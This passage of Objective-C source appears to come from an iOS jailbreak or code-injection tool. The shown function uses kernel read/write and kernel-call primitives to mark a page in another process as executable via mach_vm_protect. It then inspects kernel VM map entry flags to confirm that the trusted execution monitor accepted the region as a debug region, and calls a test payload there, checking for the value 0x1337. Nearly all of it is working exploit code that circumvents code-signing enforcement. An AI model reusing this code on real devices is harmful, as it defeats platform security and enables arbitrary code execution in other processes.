                @"TCVMPROBE REMOTE mach_task_self_ read failed port=%llu err=%@",
                (unsigned long long)taskPort,
                readError.localizedDescription ?: @"unknown"]);
        }
    } else {
        TCTweakCoreWatcherLog(@"TCVMPROBE REMOTE mach_task_self_ unavailable");
    }
    if (haveTaskPort) {
        uint64_t vmArgs[8] = {taskPort, va, 0x4000, 0 /*set_max*/,
            VM_PROT_READ | VM_PROT_EXECUTE, 0, 0, 0};
        uint64_t vmRet = 0;
        NSError *vmError = nil;
        if (krw_duo_general_call_name("mach_vm_protect", vmArgs, &vmRet,
                                      &vmError)) {
            kr = (kern_return_t)(int32_t)(uint32_t)vmRet;
            haveMachResult = YES;
        } else {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE REMOTE mach_vm_protect call failed: %@",
                vmError.localizedDescription ?: @"unknown"]);
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE mach_vm_protect ok=%d kr=0x%x",
        haveMachResult, (unsigned)kr]);

    uint64_t entry = 0;
    uint32_t flags = 0, scanned = 0;
    BOOL entryFound = EPFindEntry(kernel, map, va, &entry, &flags, &scanned);
    if (entryFound) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE found entry=0x%llx scanned=%u %@",
            (unsigned long long)entry, scanned, EPDescribeFlags(flags)]);
    } else {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE entry lookup failed va=0x%llx scanned=%u",
            (unsigned long long)va, scanned]);
    }
    uint64_t postWord = 0;
    if (entryFound && EPRead(kernel, entry + EPEntryFlagsOffset, &postWord,
                             sizeof(postWord))) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE post-protect entry=0x%llx %@",
            (unsigned long long)entry,
            EPDescribeFlags((uint32_t)(postWord & 0xffffffffULL))]);
    } else {
        postWord = (uint64_t)flags;
    }
    uint32_t postFlags = (uint32_t)(postWord & 0xffffffffULL);
    BOOL associated = (postFlags & EPFlagCSMAssociated) &&
        (postFlags & EPFlagXNUUserDebug) &&
        ((postFlags & EPFlagProtMask) >> EPFlagProtShift) ==
            (VM_PROT_READ | VM_PROT_EXECUTE);
    if (!haveMachResult || kr != KERN_SUCCESS || !associated) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE TXM debug-region association failed "
            @"haveMach=%d kr=0x%x associated=%d flags=0x%08x",
            haveMachResult, (unsigned)kr, associated, postFlags]);
        if (error) *error = EPError(34, [NSString stringWithFormat:
            @"TXM refused debug region association (kr=0x%x flags=0x%08x)",
            (unsigned)kr, postFlags]);
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE TXM debug region associated entry=0x%llx",
        (unsigned long long)entry]);

    uint64_t result = 0;
    callError = nil;
    if (!krw_duo_general_call_address(va, NULL, &result, &callError)) {
        if (error) *error = callError ?: EPError(28, @"target payload call failed");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE call result=0x%llx",
        (unsigned long long)result]);
    if ((uint32_t)result != 0x1337) {
        if (error) *error = EPError(29, [NSString stringWithFormat:
            @"unexpected target payload result 0x%llx",
            (unsigned long long)result]);
        return NO;
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"va=0x%llx entry=0x%llx scanned=%u result=0x%llx",
        (unsigned long long)va, (unsigned long long)entry, scanned,
        (unsigned long long)result];
    return YES;
}
